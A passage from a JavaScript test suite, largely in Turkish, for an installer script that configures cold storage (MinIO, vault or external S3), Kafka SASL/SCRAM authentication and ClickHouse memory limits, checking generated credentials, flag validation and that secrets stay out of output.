    const noKey = await runInstall(await box(), ['--yes', '--no-start', ...setPorts(b), '--cold-mode', 'vault', '--vault-host', '192.0.2.183']);
    assert.notEqual(noKey.code, 0);
    assert.match(noKey.stderr, /--vault-host-key gerekir/);
    const noImg = await runInstall(await box(), args, { QUBESIGHT_VAULT_SSH_PASSWORD: PW });
    assert.notEqual(noImg.code, 0);
    assert.match(noImg.stderr, /Kasa imajı .* yok/);
  });

  it('yeni kurulumda varsayılan yerel MinIO: değerler .env\'ye yazılır, MinIO kimlik bilgileri rastgele üretilir ve soğuk depoya verilir', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', '--no-start', ...setPorts(b)]);
    assert.equal(r.code, 0, r.stderr);
    const e = envOf(b.readEnv());
    assert.equal(e.QUBESIGHT_COLD_MODE, 'local');
    assert.equal(e.QUBESIGHT_HOT_DAYS, '365');
    assert.equal(e.QUBESIGHT_COLD_YEARS, '5');
    assert.equal(e.QUBESIGHT_COLD_S3_ENDPOINT, 'minio:9000', 'compose servis adı (konteyner adı qubesight_minio değil)');
    assert.equal(e.QUBESIGHT_COLD_S3_SECURE, 'false');
    assert.equal(e.QUBESIGHT_COLD_S3_BUCKET, 'qubesight-worm');
    assert.match(e.MINIO_ROOT_USER, /^qsminio[0-9a-f]{12}$/, 'eski sabit kullanıcı adı (qubesight) değil');
    assert.match(e.MINIO_ROOT_PASSWORD, /^[0-9a-f]{32}$/);
    assert.equal(e.QUBESIGHT_COLD_S3_ACCESS_KEY, e.MINIO_ROOT_USER);
    assert.equal(e.QUBESIGHT_COLD_S3_SECRET_KEY, e.MINIO_ROOT_PASSWORD);
    assert.ok(e.COMPOSE_PROFILES.split(',').includes('minio'), e.COMPOSE_PROFILES);
    assert.ok(!e.TOPOLOGY_OPTIONAL_NODES.split(',').includes('minio-s3'), e.TOPOLOGY_OPTIONAL_NODES);
    assert.equal(e.CLICKHOUSE_STORAGE_CONFIG, './pipeline/clickhouse/storage.local.xml', 'soğuk depo ClickHouse\'un S3 katmanını açmaz');
    assert.doesNotMatch(r.stdout + r.stderr, new RegExp(e.MINIO_ROOT_PASSWORD), 'gizli değer ekrana yazılmaz');

    // A re-run keeps everything; only the given flag changes.
    assert.equal((await runInstall(b, ['--yes', '--no-start'])).code, 0);
    assert.deepEqual(envOf(b.readEnv()), e);
    assert.equal((await runInstall(b, ['--yes', '--no-start', '--hot-days', '90', '--cold-years', '10', '--cold-bucket', 'qs-arsiv.2026'])).code, 0);
    const e2 = envOf(b.readEnv());
    assert.equal(e2.QUBESIGHT_HOT_DAYS, '90');
    assert.equal(e2.QUBESIGHT_COLD_YEARS, '10');
    assert.equal(e2.QUBESIGHT_COLD_S3_BUCKET, 'qs-arsiv.2026');
    assert.equal(e2.MINIO_ROOT_PASSWORD, e.MINIO_ROOT_PASSWORD);
  });

  it('geçersiz değerler reddedilir; .env yazılmaz', async () => {
    const b = await box();
    for (const [args, re, env] of [
      [['--hot-days', '6'], /--hot-days 7 ile 3650/],
      [['--hot-days', '3651'], /--hot-days 7 ile 3650/],
      [['--hot-days', 'otuz'], /--hot-days 7 ile 3650/],
      [['--cold-years', '0'], /--cold-years 1 ile 30/],
      [['--cold-years', '31'], /--cold-years 1 ile 30/],
      [['--cold-mode', 'cloud'], /local, vault, external ya da off/],
      [['--cold-bucket', 'Bad_Bucket'], /--cold-bucket 3-63/],
      [['--cold-endpoint', '10.0.0.5:9100'], /yalnızca --cold-mode external/],
      [['--cold-mode', 'local', '--cold-access-key', 'ak'], /yalnızca --cold-mode external/],
      [['--cold-mode', 'external', '--cold-endpoint', 'qubesight_minio:9000'], /alt çizgi/],
      [['--cold-mode', 'external', '--cold-endpoint', '10.0.0.5'], /HOST:PORT/],
      [['--cold-mode', 'external', '--cold-endpoint', '10.0.0.5:70000'], /HOST:PORT/],
      [['--cold-mode', 'external', '--cold-access-key', 'a b'], /--cold-access-key 3-128/],
      [['--cold-mode', 'external'], /gizli anahtarı 8-128/, { QUBESIGHT_COLD_S3_SECRET_KEY: 'kisa$x' }],
    ]) {
      const r = await runInstall(b, ['--yes', '--no-start', ...args], env || {});
      assert.equal(r.code, 1, `${args.join(' ')} reddedilmeli`);
      assert.match(r.stderr, re, args.join(' '));
    }
    assert.equal(b.readEnv(), '', 'doğrulama hatasında .env oluşmamalı');
  });

  it('harici depo: adres, https, bucket ve anahtarlar yazılır; gizli anahtar ortam değişkeninden gelir ve görünmez; MinIO profili açılmaz', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', '--no-start', ...setPorts(b), '--cold-mode', 'external', '--cold-endpoint', 'https://worm.example.local:9100/', '--cold-access-key', 'qs-writer', '--cold-bucket', 'qs-worm', '--hot-days', '14', '--cold-years', '7'], { QUBESIGHT_COLD_S3_SECRET_KEY: SECRET });
    assert.equal(r.code, 0, r.stderr);
    const e = envOf(b.readEnv());
    assert.equal(e.QUBESIGHT_COLD_MODE, 'external');
    assert.equal(e.QUBESIGHT_COLD_S3_ENDPOINT, 'worm.example.local:9100');
    assert.equal(e.QUBESIGHT_COLD_S3_SECURE, 'true', 'https:// verildi');
    assert.equal(e.QUBESIGHT_COLD_S3_BUCKET, 'qs-worm');
    assert.equal(e.QUBESIGHT_COLD_S3_ACCESS_KEY, 'qs-writer');
    assert.equal(e.QUBESIGHT_COLD_S3_SECRET_KEY, SECRET);
    assert.equal(e.QUBESIGHT_HOT_DAYS, '14');
    assert.equal(e.QUBESIGHT_COLD_YEARS, '7');
    assert.ok(!e.COMPOSE_PROFILES.split(',').includes('minio'), e.COMPOSE_PROFILES);
    assert.ok(!(r.stdout + r.stderr + b.calls()).includes(SECRET), 'gizli anahtar çıktıda ya da docker çağrılarında görünmemeli');
    // The next run (without flags) keeps it; --cold-secure false explicitly switches to HTTP.
    assert.equal((await runInstall(b, ['--yes', '--no-start'])).code, 0);
    assert.deepEqual(envOf(b.readEnv()), e);
    assert.equal((await runInstall(b, ['--yes', '--no-start', '--cold-mode', 'external', '--cold-secure', 'false'])).code, 0);
    assert.equal(envOf(b.readEnv()).QUBESIGHT_COLD_S3_SECURE, 'false');
    assert.equal(envOf(b.readEnv()).QUBESIGHT_COLD_S3_SECRET_KEY, SECRET);

    // The address and keys are required when switching to an external store.
    const c = await box();
    const missing = await runInstall(c, ['--yes', '--no-start', ...setPorts(c), '--cold-mode', 'external', '--cold-endpoint', '10.0.0.5:9100', '--cold-access-key', 'qs-writer']);
    assert.equal(missing.code, 1);
    assert.match(missing.stderr, /gizli anahtar/);
  });

  it('harici depo bulut kimliğiyle (AWS Marketplace): anahtar yazılmaz, ClickHouse rol yapılandırması seçilir; pazaryeri anahtarları --set ile', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', '--no-start', ...setPorts(b), '--cold-mode', 'external', '--cold-auth', 'iam', '--cold-endpoint', 's3.eu-west-1.amazonaws.com:443',
      '--cold-secure', 'true', '--cold-region', 'eu-west-1', '--cold-bucket', 'qs-archive-1', '--cold-lock-mode', 'GOVERNANCE',
      '--set', 'QUBESIGHT_MARKETPLACE=aws', '--set', 'QUBESIGHT_AWS_PRODUCT_SKU=prod-abc123', '--set', 'QUBESIGHT_AWS_REGION=eu-west-1']);
    assert.equal(r.code, 0, r.stderr);
    const e = envOf(b.readEnv());
    assert.equal(e.QUBESIGHT_COLD_MODE, 'external');
    assert.equal(e.QUBESIGHT_COLD_S3_AUTH, 'iam');
    assert.equal(e.QUBESIGHT_COLD_S3_REGION, 'eu-west-1');
    assert.equal(e.QUBESIGHT_COLD_S3_ENDPOINT, 's3.eu-west-1.amazonaws.com:443');
    assert.equal(e.QUBESIGHT_COLD_S3_SECURE, 'true');
    assert.equal(e.QUBESIGHT_COLD_LOCK_MODE, 'GOVERNANCE');
    assert.equal(e.QUBESIGHT_COLD_S3_ACCESS_KEY || '', '');
    assert.equal(e.QUBESIGHT_COLD_S3_SECRET_KEY || '', '');
    assert.equal(e.CLICKHOUSE_S3_AUTH_CONFIG, './pipeline/clickhouse/s3-auth.instance-role.xml');
    assert.equal(e.QUBESIGHT_MARKETPLACE, 'aws');
    assert.equal(e.QUBESIGHT_AWS_PRODUCT_SKU, 'prod-abc123');
    assert.equal(e.QUBESIGHT_BACKUP_METHOD, 'minio', 'yedek yeri kilitli depo');
    // A re-run keeps it.
    assert.equal((await runInstall(b, ['--yes', '--no-start'])).code, 0);
    assert.deepEqual(envOf(b.readEnv()), e);
    for (const [args, re] of [
      [['--cold-mode', 'external', '--cold-auth', 'iam', '--cold-endpoint', 's3.us-east-1.amazonaws.com:443', '--cold-access-key', 'AKIAX'], /erişim anahtarı verilmez/],
      [['--cold-mode', 'external', '--cold-auth', 'role'], /keys ya da iam/],
      [['--cold-mode', 'external', '--cold-auth', 'iam'], /--cold-endpoint gerekir/],
      [['--cold-mode', 'local', '--cold-auth', 'iam'], /yalnızca --cold-mode external/],
      [['--cold-lock-mode', 'weak'], /COMPLIANCE ya da GOVERNANCE/],
      [['--set', 'QUBESIGHT_MARKETPLACE=gcp'], /boş, aws ya da azure/],
      [['--set', 'QUBESIGHT_AWS_PRODUCT_SKU=a b'], /QUBESIGHT_AWS_PRODUCT_SKU/],
      [['--set', 'BOOTSTRAP_ADMIN_MUST_CHANGE=maybe'], /boş, true ya da false/],
      [['--set', 'BOOTSTRAP_ADMIN_CREDENTIALS_IN=s3-bucket'], /aws-secrets-manager ya da azure-key-vault/],
    ]) {
      const c = await box();
      const x = await runInstall(c, ['--yes', '--no-start', ...setPorts(c), ...args]);
      assert.equal(x.code, 1, `${args.join(' ')} reddedilmeli`);
      assert.match(x.stderr, re, args.join(' '));
    }
    // The Azure Marketplace first boot (deploy/azure/firstboot) passes QUBESIGHT_MARKETPLACE=azure; it is accepted and written.
    const az = await box();
    const y = await runInstall(az, ['--yes', '--no-start', ...setPorts(az), '--set', 'QUBESIGHT_MARKETPLACE=azure']);
    assert.equal(y.code, 0, y.stderr);
    assert.equal(envOf(az.readEnv()).QUBESIGHT_MARKETPLACE, 'azure');
    // The marketplace first boot makes the install administrator open as "password must be changed on first login" (goes to the control-plane from .env).
    const mc = await box();
    const z = await runInstall(mc, ['--yes', '--no-start', ...setPorts(mc), '--set', 'BOOTSTRAP_ADMIN_MUST_CHANGE=true', '--set', 'BOOTSTRAP_ADMIN_CREDENTIALS_IN=azure-key-vault']);
    assert.equal(z.code, 0, z.stderr);
    assert.equal(envOf(mc.readEnv()).BOOTSTRAP_ADMIN_MUST_CHANGE, 'true');
    assert.equal(envOf(mc.readEnv()).BOOTSTRAP_ADMIN_CREDENTIALS_IN, 'azure-key-vault');
  });

  it('--cold-mode off: soğuk depo kapalı, MinIO açılmaz; --no-minio yerel soğuk depoda MinIO\'yu kapatmaz', async () => {
    const b = await box();
    assert.equal((await runInstall(b, ['--yes', '--no-start', ...setPorts(b), '--cold-mode', 'off'])).code, 0);
    let e = envOf(b.readEnv());
    assert.equal(e.QUBESIGHT_COLD_MODE, 'off');
    assert.ok(!e.COMPOSE_PROFILES.split(',').includes('minio'));
    const c = await box();
    const r = await runInstall(c, ['--yes', '--no-start', ...setPorts(c), '--no-minio', '--cold-mode', 'local']);
    assert.equal(r.code, 0, r.stderr);
    e = envOf(c.readEnv());
    assert.ok(e.COMPOSE_PROFILES.split(',').includes('minio'), e.COMPOSE_PROFILES);
    assert.equal(e.CLICKHOUSE_STORAGE_CONFIG, './pipeline/clickhouse/storage.local.xml');
  });

  it('soğuk depo öncesi bir kurulum, bayraksız yeniden çalıştırmada değişmez; yerel kipe geçerken hiç kullanılmamış MinIO\'nun eski kimlik bilgileri yenilenir', async () => {
    const b = await box();
    const old = fs.readFileSync(path.join(b.dir, '.env.example'), 'utf8').replace(/^MINIO_ROOT_USER=.*$/m, 'MINIO_ROOT_USER=qubesight').replace(/^MINIO_ROOT_PASSWORD=.*$/m, 'MINIO_ROOT_PASSWORD=minioadmin');
    fs.writeFileSync(path.join(b.dir, '.env'), old, { mode: 0o600 });
    const r = await runInstall(b, ['--yes', '--no-start']);
    assert.equal(r.code, 0, r.stderr);
    let e = envOf(b.readEnv());
    assert.equal(e.QUBESIGHT_COLD_MODE, undefined, 'eski kurulumda soğuk depo kendiliğinden açılmaz');
    assert.ok(!e.COMPOSE_PROFILES.split(',').includes('minio'));
    assert.match(r.stdout, /soğuk depo ayarı yok/);
    assert.equal((await runInstall(b, ['--yes', '--no-start', '--cold-mode', 'local'])).code, 0);
    e = envOf(b.readEnv());
    assert.match(e.MINIO_ROOT_USER, /^qsminio/);
    assert.match(e.MINIO_ROOT_PASSWORD, /^[0-9a-f]{32}$/);
    assert.equal(e.QUBESIGHT_COLD_S3_ACCESS_KEY, e.MINIO_ROOT_USER);

    // If MinIO data exists the root credential is not touched (if it changed MinIO cannot read its own configuration).
    const c = await box();
    fs.writeFileSync(path.join(c.dir, '.env'), old, { mode: 0o600 });
    fs.mkdirSync(path.join(c.dir, 'minio_data', '.minio.sys'), { recursive: true });
    assert.equal((await runInstall(c, ['--yes', '--no-start', '--cold-mode', 'local'])).code, 0);
    e = envOf(c.readEnv());
    assert.equal(e.MINIO_ROOT_USER, 'qubesight');
    assert.equal(e.MINIO_ROOT_PASSWORD, 'minioadmin');
  });

  it('tam kurulumda MinIO ve minio-init beklenir; sonuç satırı ve özet seçimi gösterir', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', '--progress', ...setPorts(b), '--hot-mode', 'days', '--hot-days', '45']);
    assert.equal(r.code, 0, r.stderr);
    const result = markers(r.stdout).find((m) => m.startsWith('result '));
    assert.ok(result.includes('cold_mode=local') && result.includes('hot_days=45') && result.includes('cold_years=5'), result);
    assert.match(r.stdout, /Veri saklama\s+sıcak: son 45 gün ClickHouse'ta · soğuk: 5 yıl kilitli, yerel MinIO/);
    assert.match(b.calls(), /docker inspect .*minio-init/);
  });

  it('disk doluluğu sıcak sınırında özet gün sayısını değil diski yazar', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', ...setPorts(b), '--hot-mode', 'disk', '--hot-disk-percent', '80']);
    assert.equal(r.code, 0, r.stderr);
    assert.match(r.stdout, /Veri saklama\s+sıcak: ClickHouse diski %80 dolana kadar ClickHouse'ta · soğuk: 5 yıl kilitli, yerel MinIO/);
  });

  it('kip verilmeden yalnız --hot-days gün kipini, yalnız --hot-disk-percent disk kipini seçer; ikisi birlikte kipsiz reddedilir (2.0.108)', async () => {
    // Previously --hot-days 30 alone left the disk mode (Marketplace first boots gave only --hot-days); the summary also said "disk 85%".
    const b = await box();
    const r = await runInstall(b, ['--yes', ...setPorts(b), '--hot-days', '30']);
    assert.equal(r.code, 0, r.stderr);
    let e = envOf(b.readEnv());
    assert.equal(e.QUBESIGHT_HOT_MODE, 'days');
    assert.equal(e.QUBESIGHT_HOT_DAYS, '30');
    assert.match(r.stdout, /Veri saklama\s+sıcak: son 30 gün ClickHouse'ta/);
    // On an install in day mode only --hot-disk-percent -> disk mode.
    const r2 = await runInstall(b, ['--yes', ...setPorts(b), '--hot-disk-percent', '70']);
    assert.equal(r2.code, 0, r2.stderr);
    e = envOf(b.readEnv());
    assert.equal(e.QUBESIGHT_HOT_MODE, 'disk');
    assert.equal(e.QUBESIGHT_HOT_DISK_PERCENT, '70');
    assert.match(r2.stdout, /Veri saklama\s+sıcak: ClickHouse diski %70 dolana kadar/);
    // An explicit mode always takes priority.
    const r3 = await runInstall(b, ['--yes', ...setPorts(b), '--hot-mode', 'disk', '--hot-days', '60']);
    assert.equal(r3.code, 0, r3.stderr);
    assert.equal(envOf(b.readEnv()).QUBESIGHT_HOT_MODE, 'disk');
    const both = await runInstall(await box(), ['--yes', '--no-start', ...setPorts(b), '--hot-days', '30', '--hot-disk-percent', '70']);
    assert.notEqual(both.code, 0);
    assert.match(both.stderr, /--hot-mode days\|disk ile belirtin/);
  });

  it('Marketplace ilk açılışları --hot-days\'i yalnız QS_HOT_DAYS verildiyse geçirir (yoksa ürün varsayılanı disk kipi)', () => {
    for (const f of PRESENT(['deploy/aws/firstboot/qubesight-firstboot.sh', 'deploy/azure/firstboot/qubesight-firstboot.sh'])) {
      const src = fs.readFileSync(path.join(REPO, f), 'utf8');
      assert.doesNotMatch(src, /QS_HOT_DAYS:=\d/, `${f}: QS_HOT_DAYS'e sayı varsayılanı verilmemeli`);
      assert.match(src, /\[ -z "\$QS_HOT_DAYS" \] \|\| args\+=\(--hot-days "\$QS_HOT_DAYS"\)/, f);
      const code = src.split('\n').filter((l) => !/^\s*#/.test(l)).map((l) => l.replace(/\s+#.*$/, '')).join('\n');
      assert.doesNotMatch(code.replace(/\[ -z "\$QS_HOT_DAYS" \] \|\| args\+=\(--hot-days "\$QS_HOT_DAYS"\)/, ''), /--hot-days/, `${f}: koşulsuz --hot-days kalmamalı`);
    }
  });

  it('yardımda anlatılır', async () => {
    const b = await box();
    const r = await runInstall(b, ['--help']);
    for (const flag of ['--hot-days N', '--cold-years N', '--cold-mode local|vault|external|off', '--vault-host ADDRESS', '--vault-host-key', 'QUBESIGHT_VAULT_SSH_PASSWORD', '--cold-endpoint HOST:PORT', '--cold-secure', '--cold-bucket NAME', '--cold-access-key', '--cold-secret-key', 'QUBESIGHT_COLD_S3_SECRET_KEY', 'COMPLIANCE']) {
      assert.ok(r.stdout.includes(flag), `${flag} yardımda yok`);
    }
  });
});

describe('Kafka kimlik doğrulaması (SASL/SCRAM + ACL)', () => {
  const envOf = (text) => Object.fromEntries(text.split('\n').filter((l) => /^[A-Z][A-Z0-9_]*=/.test(l)).map((l) => [l.slice(0, l.indexOf('=')), l.slice(l.indexOf('=') + 1)]));
  const stdinOf = (b, n) => fs.readFileSync(path.join(b.dir, '.fake-docker', `kafka_auth.${n}.stdin`), 'utf8');
  const KEYS = ['KAFKA_ADMIN_PASSWORD', 'KAFKA_WORKER_PASSWORD', 'KAFKA_INGEST_PASSWORD', 'KAFKA_FILEBEAT_PASSWORD'];

  it('yeni kurulumda istemcilerden önce açılır: parolalar üretilir, betiğe standart girdiyle gider, rpk kimlik dosyası 0600 yazılır', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', '--progress', ...setPorts(b)]);
    assert.equal(r.code, 0, r.stderr);
    const e = envOf(b.readEnv());
    assert.equal(e.KAFKA_SASL_ENABLED, 'true');
    for (const k of KEYS) assert.match(e[k], /^[0-9a-f]{48}$/, k);
    assert.equal(new Set(KEYS.map((k) => e[k])).size, 4, 'her kullanıcının parolası ayrı');
    const input = stdinOf(b, 1);
    assert.match(input, /^export RPK_USER=qs-admin RPK_SASL_MECHANISM=SCRAM-SHA-256$/m);
    assert.ok(input.includes(`export RPK_PASS=${e.KAFKA_ADMIN_PASSWORD}\n`));
    assert.ok(input.includes(`export QS_KAFKA_WORKER_PASSWORD=${e.KAFKA_WORKER_PASSWORD}\n`));
    assert.ok(input.includes(`export QS_KAFKA_INGEST_PASSWORD=${e.KAFKA_INGEST_PASSWORD}\n`));
    assert.ok(input.includes(`export QS_KAFKA_FILEBEAT_PASSWORD=${e.KAFKA_FILEBEAT_PASSWORD}\n`));
    assert.ok(input.includes(fs.readFileSync(path.join(b.dir, 'pipeline/redpanda/kafka-auth.sh'), 'utf8')), 'betiğin tamamı gitmeli');
    for (const k of KEYS) {
      assert.ok(!b.calls().includes(e[k]), `${k} docker komut satırına sızmamalı`);
      assert.ok(!(r.stdout + r.stderr).includes(e[k]), `${k} çıktıda görünmemeli`);
    }
    const rpkEnv = path.join(b.dir, 'secrets', 'kafka_rpk.env');
    assert.equal(fs.readFileSync(rpkEnv, 'utf8'), `RPK_USER=qs-admin\nRPK_PASS=${e.KAFKA_ADMIN_PASSWORD}\nRPK_SASL_MECHANISM=SCRAM-SHA-256\n`);
    assert.equal(fs.statSync(rpkEnv).mode & 0o777, 0o600);
    // Order: first only redpanda, then the script, then redpanda again with the credentials file, finally the whole stack.
    const calls = b.calls().split('\n');
    const at = (re) => calls.findIndex((l) => re.test(l));
    const upRedpanda = at(/compose up -d redpanda$/);
    const auth = at(/compose exec -T redpanda bash -s/);
    const recreate = at(/compose up -d --no-deps --force-recreate redpanda$/);
    const upAll = calls.findIndex((l, i) => i > recreate && /compose up -d\s*$/.test(l));
    assert.ok(upRedpanda >= 0 && upRedpanda < auth && auth < recreate && recreate < upAll, calls.join('\n'));
    assert.ok(markers(r.stdout).includes('detail start Kafka SASL/SCRAM + ACL'));
    assert.match(r.stdout, /Kafka SASL\/SCRAM-SHA-256 \+ ACL açık: Filebeat kullanıcısı qs-filebeat/);

    // Re-run: passwords are kept, the step is re-verified idempotently (clients are not stopped beforehand).
    const again = await runInstall(b, ['--yes', ...setPorts(b)]);
    assert.equal(again.code, 0, again.stderr);
    const e2 = envOf(b.readEnv());
    for (const k of KEYS) assert.equal(e2[k], e[k], `${k} korunmalı`);
    assert.ok(stdinOf(b, 2).includes(`export RPK_PASS=${e.KAFKA_ADMIN_PASSWORD}\n`), 'yeniden çalıştırmada doğrulama yapılmalı');
    assert.match(again.stdout, /Kafka kullanıcıları, konuları ve ACL'leri doğrulandı/);
  });

  describe('broker usage report (enable_metrics_reporter) on an installation without SASL', () => {
    const rpkCalls = (b) => {
      const f = path.join(b.dir, '.fake-docker', 'rpk_calls');
      return fs.existsSync(f) ? fs.readFileSync(f, 'utf8').trim().split('\n') : [];
    };
    const oldBox = async () => {
      const b = await box();
      fs.mkdirSync(path.join(b.dir, 'redpanda_data', 'redpanda'), { recursive: true }); // data of an older install: SASL is not switched on by itself
      return b;
    };
    it('an old broker with the report on: switched off once, read-only afterwards', async () => {
      const b = await oldBox();
      const r = await runInstall(b, ['--yes', ...setPorts(b)], { FAKE_BROKER_REPORT: 'true' });
      assert.equal(r.code, 0, r.stderr);
      assert.deepEqual(rpkCalls(b), ['get', 'set']);
      assert.match(r.stdout, /Redpanda: günlük kullanım raporu .* kapatıldı/);
      const again = await runInstall(b, ['--yes', ...setPorts(b)], { FAKE_BROKER_REPORT: 'true' });
      assert.equal(again.code, 0, again.stderr);
      assert.deepEqual(rpkCalls(b), ['get', 'set', 'get'], 'the second run reads false and writes nothing');
    });
    it('already off, a broker without the property, or a failing write never stops the installation', async () => {
      for (const [env, calls, warnRe] of [
        [{ FAKE_BROKER_REPORT: 'false' }, ['get'], null],
        [{ FAKE_BROKER_REPORT: 'absent' }, ['get'], null],
        [{ FAKE_BROKER_REPORT: 'true', FAKE_BROKER_REPORT_SET: 'fail' }, ['get', 'set'], /Redpanda: günlük kullanım raporu kapatılamadı/],
      ]) {
        const b = await oldBox();
        const r = await runInstall(b, ['--yes', ...setPorts(b)], env);
        assert.equal(r.code, 0, r.stderr);
        assert.deepEqual(rpkCalls(b), calls);
        if (warnRe) assert.match(r.stdout + r.stderr, warnRe);
      }
    });
  });

  it('SASL\'sız eski kurulum kendiliğinden geçirilmez; --enable-kafka-auth geçirir ve yama ile yönetilen kurulumda istemcileri yeniden oluşturur', async () => {
    const b = await box();
    fs.mkdirSync(path.join(b.dir, 'redpanda_data', 'redpanda'), { recursive: true });
    const first = await runInstall(b, ['--yes', ...setPorts(b)]);
    assert.equal(first.code, 0, first.stderr);
    let e = envOf(b.readEnv());
    assert.ok(!e.KAFKA_SASL_ENABLED, 'eski kurulumda SASL kendiliğinden açılmamalı');
    assert.ok(!e.KAFKA_ADMIN_PASSWORD, 'parola da üretilmemeli');
    assert.ok(!b.ran('kafka_auth.1.stdin'));
    assert.match(first.stdout, /Kafka kimlik doğrulaması KAPALI.*--enable-kafka-auth/);

    fs.appendFileSync(path.join(b.dir, '.env'), 'QUBESIGHT_RELEASE=2.0.64\n');
    const r = await runInstall(b, ['--yes', '--no-build', '--enable-kafka-auth', ...setPorts(b)]);
    assert.equal(r.code, 0, r.stderr);
    e = envOf(b.readEnv());
    assert.equal(e.KAFKA_SASL_ENABLED, 'true');
    for (const k of KEYS) assert.match(e[k], /^[0-9a-f]{48}$/, k);
    assert.ok(b.ran('kafka_auth.1.stdin'));
    assert.match(b.calls(), /compose up -d --no-recreate redpanda/);
    assert.match(b.calls(), /compose up -d --no-deps --force-recreate vector control-plane worker snmp-trap/);
  });

  it('betik başarısızsa kurulum durur ve KAFKA_SASL_ENABLED yazılmaz (yeniden çalıştırılabilir)', async () => {
    const b = await box({ FAKE_DOCKER_FAIL: 'kafka_auth' });
    const r = await runInstall(b, ['--yes', ...setPorts(b)]);
    assert.equal(r.code, 1);
    assert.match(r.stderr, /Kafka kimlik doğrulaması kurulamadı/);
    const e = envOf(b.readEnv());
    assert.ok(!e.KAFKA_SASL_ENABLED);
    assert.match(e.KAFKA_ADMIN_PASSWORD, /^[0-9a-f]{48}$/, 'parolalar yeniden denemede aynı kalsın diye .env\'de durur');
    assert.ok(!fs.existsSync(path.join(b.dir, 'secrets', 'kafka_rpk.env')));
  });

  it('yardımda anlatılır', async () => {
    const r = await runInstall(await box(), ['--help']);
    assert.ok(r.stdout.includes('--enable-kafka-auth'));
  });
});

describe('ClickHouse bellek sınırı (kapasite hedefi verilmeyen kurulum)', () => {
  const chMem = (b) => (b.readEnv().match(/^CLICKHOUSE_MEMORY=(.*)$/m) || [])[1];
  const setMem = (b, v) => fs.writeFileSync(path.join(b.dir, '.env'), b.readEnv().replace(/^CLICKHOUSE_MEMORY=.*$/m, `CLICKHOUSE_MEMORY=${v}`));
  it('makinenin belleğinin dörtte biri olur (en az 4G, en çok 16G)', async () => {
    for (const [mem, want] of [['33285996544', '7G'], ['137438953472', '16G'], ['17179869184', '4G'], ['8589934592', '4G']]) {
      const b = await box({ FAKE_DOCKER_MEM: mem, FAKE_DOCKER_PODMAN: '1' });
      const r = await runInstall(b, ['--yes', '--no-start', ...setPorts(b)]);
      assert.equal(r.code, 0, r.stderr);
      assert.equal(chMem(b), want, `${mem} bayt bellek`);
    }
  });
  // 2.0.140 (lab, Dec 9): node 1 was rebuilt and the old 4G was written back by hand; nothing in the product ever looked at it again, so ClickHouse
  // ran with a 4.3 GB container on a 31 GB host. A limit that is still the template default is recomputed on every run.
  it('hâlâ şablon varsayılanı (4G) olan var olan kurulumun sınırı makineye göre yeniden hesaplanır (elle geri yazılan 4G, büyüyen makine)', async () => {
    const b = await box({ FAKE_DOCKER_MEM: '17179869184' });
    assert.equal((await runInstall(b, ['--yes', '--no-start', ...setPorts(b)])).code, 0);
    assert.equal(chMem(b), '4G');
    const again = await runInstall(b, ['--yes', '--no-start', ...setPorts(b)], { FAKE_DOCKER_MEM: '33647652864', FAKE_DOCKER_PODMAN: '1' });
    assert.equal(again.code, 0, again.stderr);
    assert.equal(chMem(b), '7G', 'büyüyen makinede 4G yeniden hesaplanır');
    assert.match(again.stdout, /ClickHouse bellek sınırı makinenin belleğine göre 7G/);
  });
  it('ayarlanmış değerlere dokunulmaz: başka bir değer, CLICKHOUSE_LIMITS_AUTO=0, kapasite hedefi', async () => {
    for (const [name, prep] of [
      ['ayarlı 5G', (b) => setMem(b, '5G')],
      ['sabitlenmiş 4G', (b) => { setMem(b, '4G'); fs.appendFileSync(path.join(b.dir, '.env'), 'CLICKHOUSE_LIMITS_AUTO=0\n'); }],
      ['kapasite hedefi var', (b) => { setMem(b, '4G'); fs.appendFileSync(path.join(b.dir, '.env'), 'EXPECTED_TPS=5000\n'); }],
    ]) {
      const b = await box({ FAKE_DOCKER_MEM: '17179869184' });
      assert.equal((await runInstall(b, ['--yes', '--no-start', ...setPorts(b)])).code, 0);
      prep(b);
      const before = chMem(b);
      const again = await runInstall(b, ['--yes', '--no-start', ...setPorts(b)], { FAKE_DOCKER_MEM: '137438953472' });
      assert.equal(again.code, 0, again.stderr);
      assert.equal(chMem(b), before, name);
    }
  });
});

describe('install.sh --resize-clickhouse (2.0.140: var olan düğümde yalnız ClickHouse sınırını düzeltir)', () => {
  const env = (b) => b.readEnv();
  const val = (b, k) => (env(b).match(new RegExp(`^${k}=(.*)$`, 'm')) || [])[1];
  const bigHost = { FAKE_DOCKER_MEM: '33647652864', FAKE_DOCKER_NCPU: '8', FAKE_DOCKER_PODMAN: '1', QS_RESIZE_STEP: '0', QS_RESIZE_PEER_WAIT: '0' };
  const upCalls = (b) => b.calls().split('\n').filter((l) => /compose .*\bup\b/.test(l));
  // A running install whose limits are the template's 4G / 2.0 (what node 1 had after the Dec 9 rebuild) on a 32 GB / 8 core host.
  async function node(prep) {
    const b = await box({ FAKE_DOCKER_MEM: '17179869184', FAKE_DOCKER_NCPU: '4' });
    assert.equal((await runInstall(b, ['--yes', '--no-start', ...setPorts(b)])).code, 0);
    assert.equal(val(b, 'CLICKHOUSE_MEMORY'), '4G');
    assert.equal(val(b, 'CLICKHOUSE_CPUS'), '2.0');
    fs.writeFileSync(path.join(b.dir, '.fake-docker', 'up_clickhouse'), '');
    if (prep) prep(b);
    fs.rmSync(path.join(b.dir, '.fake-docker', 'calls.log'), { force: true });
    return b;
  }
  const setEnv = (b, k, v) => fs.writeFileSync(path.join(b.dir, '.env'), env(b).replace(new RegExp(`^${k}=.*$`, 'm'), `${k}=${v}`));

  it('yardımda anlatılır', async () => {
    assert.ok((await runInstall(await box(), ['--help'])).stdout.includes('--resize-clickhouse'));
  });

  it('tek sunucu: şablon varsayılanı makineye göre yeniden hesaplanır, yalnız ClickHouse yeniden oluşturulur', async () => {
    const b = await node();
    const r = await runInstall(b, ['--resize-clickhouse'], bigHost);
    assert.equal(r.code, 0, r.stderr + r.stdout);
    assert.equal(val(b, 'CLICKHOUSE_MEMORY'), '7G');
    assert.equal(val(b, 'CLICKHOUSE_CPUS'), '6.0');
    const ups = upCalls(b);
    assert.equal(ups.length, 1, b.calls());
    assert.match(ups[0], /up -d --no-deps --force-recreate clickhouse$/);
    assert.doesNotMatch(b.calls(), /compose build|--no-recreate|down|stop|rm /);
